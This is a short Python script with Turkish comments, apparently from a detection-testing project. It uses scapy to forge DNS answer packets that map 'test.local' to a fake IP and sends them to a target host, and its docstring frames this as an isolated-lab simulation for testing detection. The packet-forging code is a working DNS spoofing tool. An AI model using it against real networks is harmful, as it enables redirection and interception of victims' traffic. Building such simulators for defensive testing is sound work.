"""
Auto_SiperCELL - DNS Sahteciliği SALDIRI SİMÜLASYONU (SADECE TEST AMAÇLI)

ÖĞRENME NOTU:
Gerçek bir DNS sunucusu kurmaya gerek yok -- scapy ile doğrudan, sahte bir
DNS CEVAP paketi oluşturup hedefe gönderiyoruz. Bu paket, "test.local"
alan adı için YANLIŞ bir IP döndürüyormuş gibi davranır. Gerçek bir ağda
bu tür bir cevabı gönderebilmek için saldırganın ağ trafiğini görebilecek
bir konumda olması (örn. ARP sahteciliğiyle MITM konumuna geçmesi)
gerekirdi -- biz burada sadece TESPİT mantığını izole test ediyoruz, tam
saldırı zincirini değil.

GÜVENLİK UYARISI: SADECE kendi izole test ağınızda çalıştırın.
"""

import sys
import time

from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send


def sahte_dns_cevabi_gonder(hedef_ip: str, domain: str, sahte_ip: str) -> None:
    paket = (
        IP(dst=hedef_ip) /
        UDP(sport=53, dport=53) /
        DNS(
            id=1234,
            qr=1,  # 1 = bu bir CEVAP
            qd=DNSQR(qname=domain),
            an=DNSRR(rrname=domain, rdata=sahte_ip, ttl=60),
        )
    )
    send(paket, verbose=False)


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Kullanım: sudo python3 dns_saldiri_uret.py <hedef_ip>")
        print("Örnek:    sudo python3 dns_saldiri_uret.py 192.168.56.102")
        sys.exit(1)

    hedef_ip = sys.argv[1]
    domain = "test.local"
    sahte_ip = "66.66.66.66"

    print(f"'{domain}' için sahte DNS cevabı gönderiliyor -> {sahte_ip}")
    for i in range(3):
        sahte_dns_cevabi_gonder(hedef_ip, domain, sahte_ip)
        print(f"  Gönderildi ({i + 1}/3)")
        time.sleep(1.0)
